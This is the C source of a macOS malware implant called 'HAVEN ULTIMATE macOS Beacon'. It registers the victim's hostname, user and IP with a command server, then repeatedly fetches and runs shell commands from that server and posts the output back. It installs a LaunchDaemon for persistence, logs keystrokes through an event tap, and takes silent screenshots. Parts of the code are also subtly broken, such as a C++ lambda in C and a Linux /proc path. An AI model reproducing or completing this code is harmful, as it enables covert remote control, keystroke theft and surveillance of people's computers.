/*
 * beacon.c — Main macOS Implant
 * HAVEN ULTIMATE macOS Beacon — Complete Implementation
 */

#include "beacon.h"

// ─── Global Variables ─────────────────────────────────────────
char g_implant_id[17] = {0};
int g_sleep_interval = SLEEP_DEFAULT;
int g_jitter_percent = JITTER_DEFAULT;
int g_running = 1;
char* g_temp_path = NULL;
pthread_t g_keylog_thread = {0};
CURL* g_curl = NULL;
pthread_mutex_t g_comm_mutex = PTHREAD_MUTEX_INITIALIZER;

// ─── Utility Functions ────────────────────────────────────────

char* generate_id(void) {
    char* id = malloc(17);
    if (!id) return NULL;
    
    const char* chars = "abcdef0123456789";
    int fd = open("/dev/urandom", O_RDONLY);
    if (fd >= 0) {
        unsigned char buffer[8];
        if (read(fd, buffer, 8) == 8) {
            for (int i = 0; i < 16; i++) {
                id[i] = chars[(buffer[i] + buffer[(i + 1) % 8]) % 16];
            }
            id[16] = '\0';
        }
        close(fd);
        return id;
    }
    
    // Fallback
    srand((unsigned int)time(NULL));
    for (int i = 0; i < 16; i++) {
        id[i] = chars[rand() % 16];
    }
    id[16] = '\0';
    return id;
}

char* base64_encode(const unsigned char* input, int len) {
    static const char* b64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    char* output = malloc((len * 4 / 3) + 4);
    if (!output) return NULL;
    
    int i = 0, j = 0;
    unsigned char a, b, c;
    
    for (i = 0; i < len; i += 3) {
        a = input[i];
        b = (i + 1 < len) ? input[i + 1] : 0;
        c = (i + 2 < len) ? input[i + 2] : 0;
        
        output[j++] = b64[a >> 2];
        output[j++] = b64[((a & 0x03) << 4) | (b >> 4)];
        output[j++] = (i + 1 < len) ? b64[((b & 0x0F) << 2) | (c >> 6)] : '=';
        output[j++] = (i + 2 < len) ? b64[c & 0x3F] : '=';
    }
    output[j] = '\0';
    return output;
}

unsigned char* base64_decode(const char* input, int* out_len) {
    static const unsigned char b64_decode[256] = {
        0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,
        0,0,0,0,0,0,0,0,0,0,0,62,0,0,0,63,52,53,54,55,56,57,58,59,60,61,0,0,0,0,0,0,
        0,0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,0,0,0,0,0,
        0,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,0,0,0,0,0
    };
    
    int len = (int)strlen(input);
    int padding = 0;
    if (input[len - 1] == '=') padding++;
    if (input[len - 2] == '=') padding++;
    
    int out_len_val = (len * 3 / 4) - padding;
    unsigned char* output = malloc(out_len_val + 1);
    if (!output) return NULL;
    
    int i, j = 0;
    for (i = 0; i < len; i += 4) {
        unsigned char c1 = b64_decode[(unsigned char)input[i]];
        unsigned char c2 = b64_decode[(unsigned char)input[i + 1]];
        unsigned char c3 = b64_decode[(unsigned char)input[i + 2]];
        unsigned char c4 = b64_decode[(unsigned char)input[i + 3]];
        
        if (j < out_len_val) output[j++] = (c1 << 2) | (c2 >> 4);
        if (j < out_len_val) output[j++] = ((c2 & 0x0F) << 4) | (c3 >> 2);
        if (j < out_len_val) output[j++] = ((c3 & 0x03) << 6) | c4;
    }
    
    output[out_len_val] = '\0';
    if (out_len) *out_len = out_len_val;
    return output;
}

void xor_encrypt(unsigned char* data, int len, unsigned char key) {
    for (int i = 0; i < len; i++) {
        data[i] ^= key;
    }
}

void sleep_with_jitter(int base_sleep, int jitter_percent) {
    int sleep_sec = base_sleep;
    if (jitter_percent > 0) {
        int jitter_range = (jitter_percent * sleep_sec) / 100;
        int jitter_sec = (rand() % (2 * jitter_range)) - jitter_range;
        sleep_sec += jitter_sec;
    }
    if (sleep_sec < 1) sleep_sec = 1;
    if (sleep_sec > 86400) sleep_sec = 86400;
    sleep(sleep_sec);
}

int is_root(void) {
    return (getuid() == 0) ? 1 : 0;
}

char* get_temp_path(void) {
    char* path = malloc(256);
    if (!path) return NULL;
    
    const char* tmpdir = getenv("TMPDIR");
    if (tmpdir && access(tmpdir, W_OK) == 0) {
        strcpy(path, tmpdir);
    } else if (access("/tmp", W_OK) == 0) {
        strcpy(path, "/tmp");
    } else {
        strcpy(path, "/tmp");
    }
    
    int len = strlen(path);
    if (path[len - 1] != '/') {
        strcat(path, "/");
    }
    return path;
}

int daemonize(void) {
    pid_t pid = fork();
    if (pid < 0) return 0;
    if (pid > 0) exit(0);
    
    if (setsid() < 0) return 0;
    
    pid = fork();
    if (pid < 0) return 0;
    if (pid > 0) exit(0);
    
    chdir("/");
    
    close(STDIN_FILENO);
    close(STDOUT_FILENO);
    close(STDERR_FILENO);
    
    open("/dev/null", O_RDWR);
    dup(0);
    dup(0);
    
    return 1;
}

char* get_system_info(void) {
    char hostname[256];
    gethostname(hostname, sizeof(hostname));
    
    char* username = getenv("USER");
    if (!username) username = getenv("LOGNAME");
    if (!username) username = "unknown";
    
    struct utsname uname_data;
    uname(&uname_data);
    
    // Get macOS version
    char os_version[128] = "unknown";
    size_t size = sizeof(os_version);
    sysctlbyname("kern.osproductversion", os_version, &size, NULL, 0);
    
    // Get IP
    char ip[32] = "0.0.0.0";
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock >= 0) {
        struct sockaddr_in server;
        server.sin_family = AF_INET;
        server.sin_port = htons(53);
        inet_pton(AF_INET, "8.8.8.8", &server.sin_addr);
        
        if (connect(sock, (struct sockaddr*)&server, sizeof(server)) >= 0) {
            struct sockaddr_in local_addr;
            socklen_t addr_len = sizeof(local_addr);
            if (getsockname(sock, (struct sockaddr*)&local_addr, &addr_len) >= 0) {
                inet_ntop(AF_INET, &local_addr.sin_addr, ip, sizeof(ip));
            }
        }
        close(sock);
    }
    
    char* result = malloc(1024);
    if (!result) return NULL;
    
    sprintf(result, "{\"id\":\"%s\",\"hostname\":\"%s\",\"username\":\"%s\","
            "\"ip\":\"%s\",\"platform\":\"macos\",\"arch\":\"%s\","
            "\"os\":\"macOS %s\",\"pid\":%d,\"root\":%d,\"version\":\"3.0\"}",
            g_implant_id, hostname, username, ip,
            uname_data.machine, os_version,
            getpid(), is_root());
    return result;
}

// ─── AES Encryption ───────────────────────────────────────────

char* encrypt_aes(const char* data, int* out_len) {
    unsigned char key[32] = {0};
    unsigned char iv[16] = {0};
    
    for (int i = 0; i < 32 && i < (int)sizeof(ENCRYPTION_KEY); i++) {
        key[i] = ENCRYPTION_KEY ^ (i + 1);
    }
    
    RAND_bytes(iv, sizeof(iv));
    
    EVP_CIPHER_CTX* ctx = EVP_CIPHER_CTX_new();
    if (!ctx) return NULL;
    
    EVP_EncryptInit_ex(ctx, EVP_aes_256_cbc(), NULL, key, iv);
    
    int len = (int)strlen(data);
    int cipher_len = len + 16;
    unsigned char* ciphertext = malloc(cipher_len + 16);
    if (!ciphertext) {
        EVP_CIPHER_CTX_free(ctx);
        return NULL;
    }
    
    int out_len_tmp = 0;
    EVP_EncryptUpdate(ctx, ciphertext + 16, &out_len_tmp,
                     (unsigned char*)data, len);
    
    int out_len2 = 0;
    EVP_EncryptFinal_ex(ctx, ciphertext + 16 + out_len_tmp, &out_len2);
    
    EVP_CIPHER_CTX_free(ctx);
    
    memcpy(ciphertext, iv, 16);
    *out_len = 16 + out_len_tmp + out_len2;
    
    return (char*)ciphertext;
}

char* decrypt_aes(const char* data, int data_len, int* out_len) {
    if (data_len < 16) return NULL;
    
    unsigned char key[32] = {0};
    for (int i = 0; i < 32 && i < (int)sizeof(ENCRYPTION_KEY); i++) {
        key[i] = ENCRYPTION_KEY ^ (i + 1);
    }
    
    unsigned char* iv = (unsigned char*)data;
    unsigned char* ciphertext = (unsigned char*)data + 16;
    int cipher_len = data_len - 16;
    
    EVP_CIPHER_CTX* ctx = EVP_CIPHER_CTX_new();
    if (!ctx) return NULL;
    
    EVP_DecryptInit_ex(ctx, EVP_aes_256_cbc(), NULL, key, iv);
    
    unsigned char* plaintext = malloc(cipher_len + 1);
    if (!plaintext) {
        EVP_CIPHER_CTX_free(ctx);
        return NULL;
    }
    
    int out_len_tmp = 0;
    EVP_DecryptUpdate(ctx, plaintext, &out_len_tmp, ciphertext, cipher_len);
    
    int out_len2 = 0;
    EVP_DecryptFinal_ex(ctx, plaintext + out_len_tmp, &out_len2);
    
    EVP_CIPHER_CTX_free(ctx);
    
    *out_len = out_len_tmp + out_len2;
    plaintext[*out_len] = '\0';
    
    return (char*)plaintext;
}

// ─── Communication Functions ──────────────────────────────────

int beacon_communicate(const char* data, char** response) {
    pthread_mutex_lock(&g_comm_mutex);
    
    if (!g_curl) {
        g_curl = curl_easy_init();
        if (!g_curl) {
            pthread_mutex_unlock(&g_comm_mutex);
            return 0;
        }
    }
    
    char url[1024];
    sprintf(url, "http://%s:%d%s%s", SERVER, PORT, PATH, g_implant_id);
    
    curl_easy_setopt(g_curl, CURLOPT_URL, url);
    curl_easy_setopt(g_curl, CURLOPT_TIMEOUT, 30L);
    curl_easy_setopt(g_curl, CURLOPT_USERAGENT,
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X) AppleWebKit/537.36");
    curl_easy_setopt(g_curl, CURLOPT_FOLLOWLOCATION, 1L);
    curl_easy_setopt(g_curl, CURLOPT_SSL_VERIFYPEER, 0L);
    curl_easy_setopt(g_curl, CURLOPT_SSL_VERIFYHOST, 0L);
    
    struct MemoryStruct {
        char* memory;
        size_t size;
    } chunk = {0};
    
    curl_easy_setopt(g_curl, CURLOPT_WRITEFUNCTION, [](void* contents, size_t size, size_t nmemb, void* userp) -> size_t {
        size_t realsize = size * nmemb;
        struct MemoryStruct* mem = (struct MemoryStruct*)userp;
        char* ptr = realloc(mem->memory, mem->size + realsize + 1);
        if (!ptr) return 0;
        mem->memory = ptr;
        memcpy(&(mem->memory[mem->size]), contents, realsize);
        mem->size += realsize;
        mem->memory[mem->size] = 0;
        return realsize;
    });
    
    curl_easy_setopt(g_curl, CURLOPT_WRITEDATA, (void*)&chunk);
    
    if (data) {
        char* encoded = base64_encode((const unsigned char*)data, (int)strlen(data));
        if (encoded) {
            curl_easy_setopt(g_curl, CURLOPT_POSTFIELDS, encoded);
            curl_easy_setopt(g_curl, CURLOPT_POSTFIELDSIZE, (long)strlen(encoded));
            free(encoded);
        }
    }
    
    int success = 0;
    CURLcode res = curl_easy_perform(g_curl);
    if (res == CURLE_OK && chunk.memory && chunk.size > 0) {
        *response = chunk.memory;
        success = 1;
    } else {
        if (chunk.memory) free(chunk.memory);
    }
    
    pthread_mutex_unlock(&g_comm_mutex);
    return success;
}

int beacon_send_result(int task_id, const char* result, const char* error) {
    char* json = malloc(MAX_RESULT_SIZE);
    if (!json) return 0;
    
    if (error) {
        sprintf(json, "{\"task_id\":%d,\"error\":\"%s\"}", task_id, error);
    } else {
        char* encoded = base64_encode((const unsigned char*)result, (int)strlen(result));
        if (encoded) {
            sprintf(json, "{\"task_id\":%d,\"result\":\"%s\"}", task_id, encoded);
            free(encoded);
        } else {
            sprintf(json, "{\"task_id\":%d,\"result\":\"\"}", task_id);
        }
    }
    
    char* response = NULL;
    int success = beacon_communicate(json, &response);
    free(json);
    if (response) free(response);
    return success;
}

// ─── Task Execution ───────────────────────────────────────────

int beacon_execute_command(const char* cmd, char** result) {
    char* output = malloc(MAX_RESULT_SIZE);
    if (!output) return 0;
    output[0] = '\0';
    
    FILE* fp = popen(cmd, "r");
    if (!fp) {
        free(output);
        return 0;
    }
    
    char buffer[8192];
    while (fgets(buffer, sizeof(buffer), fp)) {
        strcat(output, buffer);
        if (strlen(output) > MAX_RESULT_SIZE - 8192) break;
    }
    pclose(fp);
    
    *result = output;
    return 1;
}

int beacon_process_tasks(const char* tasks_json) {
    json_t* root = json_loads(tasks_json, 0, NULL);
    if (!root) return 0;
    
    json_t* tasks_array = json_object_get(root, "tasks");
    if (!json_is_array(tasks_array)) {
        json_decref(root);
        return 0;
    }
    
    int tasks_processed = 0;
    size_t index;
    json_t* task;
    
    json_array_foreach(tasks_array, index, task) {
        if (tasks_processed >= MAX_TASKS) break;
        
        json_t* id_obj = json_object_get(task, "task_id");
        json_t* cmd_obj = json_object_get(task, "command");
        
        if (!id_obj || !cmd_obj) continue;
        
        int task_id = json_integer_value(id_obj);
        const char* cmd = json_string_value(cmd_obj);
        
        if (cmd && task_id > 0) {
            char* result = NULL;
            if (beacon_execute_command(cmd, &result)) {
                beacon_send_result(task_id, result, NULL);
                free(result);
            } else {
                beacon_send_result(task_id, NULL, "Command execution failed");
            }
            tasks_processed++;
        }
    }
    
    json_decref(root);
    return tasks_processed;
}

// ─── Persistence ──────────────────────────────────────────────

int install_persistence(void) {
    char exe_path[1024];
    ssize_t len = readlink("/proc/self/exe", exe_path, sizeof(exe_path) - 1);
    if (len < 0) {
        // macOS fallback
        uint32_t size = sizeof(exe_path);
        if (_NSGetExecutablePath(exe_path, &size) != 0) return 0;
    } else {
        exe_path[len] = '\0';
    }
    
    // LaunchDaemon
    char plist_path[256];
    sprintf(plist_path, "/Library/LaunchDaemons/com.haven.beacon.plist");
    
    FILE* f = fopen(plist_path, "w");
    if (f) {
        fprintf(f, "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n");
        fprintf(f, "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" ");
        fprintf(f, "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n");
        fprintf(f, "<plist version=\"1.0\">\n");
        fprintf(f, "<dict>\n");
        fprintf(f, "    <key>Label</key>\n");
        fprintf(f, "    <string>com.haven.beacon</string>\n");
        fprintf(f, "    <key>ProgramArguments</key>\n");
        fprintf(f, "    <array>\n");
        fprintf(f, "        <string>%s</string>\n", exe_path);
        fprintf(f, "    </array>\n");
        fprintf(f, "    <key>RunAtLoad</key>\n");
        fprintf(f, "    <true/>\n");
        fprintf(f, "    <key>KeepAlive</key>\n");
        fprintf(f, "    <true/>\n");
        fprintf(f, "</dict>\n");
        fprintf(f, "</plist>\n");
        fclose(f);
        
        chmod(plist_path, 0644);
        system("launchctl load -w /Library/LaunchDaemons/com.haven.beacon.plist");
        system("launchctl start com.haven.beacon");
        return 1;
    }
    
    return 0;
}

int remove_persistence(void) {
    system("launchctl stop com.haven.beacon 2>/dev/null");
    system("launchctl unload -w /Library/LaunchDaemons/com.haven.beacon.plist 2>/dev/null");
    unlink("/Library/LaunchDaemons/com.haven.beacon.plist");
    return 1;
}

int launchd_persist(const char* name, const char* path) {
    char plist_path[256];
    sprintf(plist_path, "/Library/LaunchDaemons/%s.plist", name);
    
    FILE* f = fopen(plist_path, "w");
    if (!f) return 0;
    
    fprintf(f, "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n");
    fprintf(f, "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" ");
    fprintf(f, "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n");
    fprintf(f, "<plist version=\"1.0\">\n");
    fprintf(f, "<dict>\n");
    fprintf(f, "    <key>Label</key>\n");
    fprintf(f, "    <string>%s</string>\n", name);
    fprintf(f, "    <key>ProgramArguments</key>\n");
    fprintf(f, "    <array>\n");
    fprintf(f, "        <string>%s</string>\n", path);
    fprintf(f, "    </array>\n");
    fprintf(f, "    <key>RunAtLoad</key>\n");
    fprintf(f, "    <true/>\n");
    fprintf(f, "    <key>KeepAlive</key>\n");
    fprintf(f, "    <true/>\n");
    fprintf(f, "</dict>\n");
    fprintf(f, "</plist>\n");
    fclose(f);
    
    chmod(plist_path, 0644);
    
    char cmd[256];
    sprintf(cmd, "launchctl load -w %s && launchctl start %s", plist_path, name);
    system(cmd);
    return 1;
}

// ─── Keylogger ─────────────────────────────────────────────────

static int g_keylog_active = 0;
static FILE* g_keylog_file = NULL;

// CGEventTap callback for keylogging
CGEventRef keylog_callback(CGEventTapProxy proxy, CGEventType type, CGEventRef event, void* refcon) {
    if (!g_keylog_active || !g_keylog_file) return event;
    
    if (type == kCGEventKeyDown) {
        CGKeyCode keycode = (CGKeyCode)CGEventGetIntegerValueField(event, kCGKeyboardEventKeycode);
        
        // Get key string
        TISInputSourceRef source = TISCopyCurrentKeyboardLayoutInputSource();
        CFDataRef layoutData = (CFDataRef)TISGetInputSourceProperty(source, kTISPropertyUnicodeKeyLayoutData);
        if (layoutData) {
            const UCKeyboardLayout* layout = (const UCKeyboardLayout*)CFDataGetBytePtr(layoutData);
            UInt32 deadKeyState = 0;
            UniChar chars[4];
            UniCharCount len = 0;
            
            UCKeyTranslate(layout, keycode, kUCKeyActionDown, 0,
                          LMGetKbdType(), 0, &deadKeyState,
                          sizeof(chars) / sizeof(UniChar), &len, chars);
            
            if (len > 0) {
                char buffer[8];
                CFStringRef str = CFStringCreateWithCharacters(NULL, chars, len);
                CFStringGetCString(str, buffer, sizeof(buffer), kCFStringEncodingUTF8);
                fprintf(g_keylog_file, "%s", buffer);
                fflush(g_keylog_file);
                CFRelease(str);
            }
        }
        CFRelease(source);
    }
    
    return event;
}

void* keylogger_thread_func(void* arg) {
    CFMachPortRef eventTap = CGEventTapCreate(
        kCGSessionEventTap,
        kCGHeadInsertEventTap,
        kCGEventTapOptionDefault,
        CGEventMaskBit(kCGEventKeyDown),
        keylog_callback,
        NULL
    );
    
    if (!eventTap) return NULL;
    
    CFRunLoopSourceRef runLoopSource = CFMachPortCreateRunLoopSource(NULL, eventTap, 0);
    CFRunLoopAddSource(CFRunLoopGetCurrent(), runLoopSource, kCFRunLoopDefaultMode);
    CGEventTapEnable(eventTap, true);
    
    CFRunLoopRun();
    
    CFRelease(runLoopSource);
    CFRelease(eventTap);
    return NULL;
}

int keylogger_start(void) {
    if (g_keylog_active) return 1;
    
    char log_path[256];
    sprintf(log_path, "%skeylog.txt", g_temp_path);
    
    g_keylog_file = fopen(log_path, "a");
    if (!g_keylog_file) return 0;
    
    g_keylog_active = 1;
    
    pthread_create(&g_keylog_thread, NULL, keylogger_thread_func, NULL);
    return 1;
}

int keylogger_stop(void) {
    g_keylog_active = 0;
    if (g_keylog_file) {
        fclose(g_keylog_file);
        g_keylog_file = NULL;
    }
    return 1;
}

// ─── Screenshot ───────────────────────────────────────────────

int screenshot(void) {
    // macOS screenshot using screencapture
    char cmd[256];
    sprintf(cmd, "screencapture -x %sscreenshot.png 2>/dev/null", g_temp_path);
    return system(cmd) == 0 ? 1 : 0;
}

// ─── Main Beacon Loop ─────────────────────────────────────────

int beacon_main(void) {
    // Daemonize
    daemonize();
    
    // Generate ID
    char* id = generate_id();
    if (id) {
        strcpy(g_implant_id, id);
        free(id);
    }
    
    // Initialize curl
    curl_global_init(CURL_GLOBAL_ALL);
    g_curl = curl_easy_init();
    if (!g_curl) {
        curl_global_cleanup();
        return 0;
    }
    
    g_temp_path = get_temp_path();
    
    // Register with server
    char* sys_info = get_system_info();
    char* response = NULL;
    if (sys_info) {
        beacon_communicate(sys_info, &response);
        free(sys_info);
        if (response) free(response);
    }
    
    // Main loop
    while (g_running) {
        char* server_response = NULL;
        
        if (beacon_communicate(NULL, &server_response) && server_response) {
            beacon_process_tasks(server_response);
            free(server_response);
        }
        
        sleep_with_jitter(g_sleep_interval, g_jitter_percent);
    }
    
    return 0;
}

void beacon_cleanup(void) {
    g_running = 0;
    keylogger_stop();
    if (g_curl) {
        curl_easy_cleanup(g_curl);
        g_curl = NULL;
    }
    curl_global_cleanup();
    free(g_temp_path);
}

// ─── Entry Point ──────────────────────────────────────────────

int main(int argc, char** argv) {
    signal(SIGCHLD, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    
    int result = beacon_main();
    beacon_cleanup();
    return result;
}
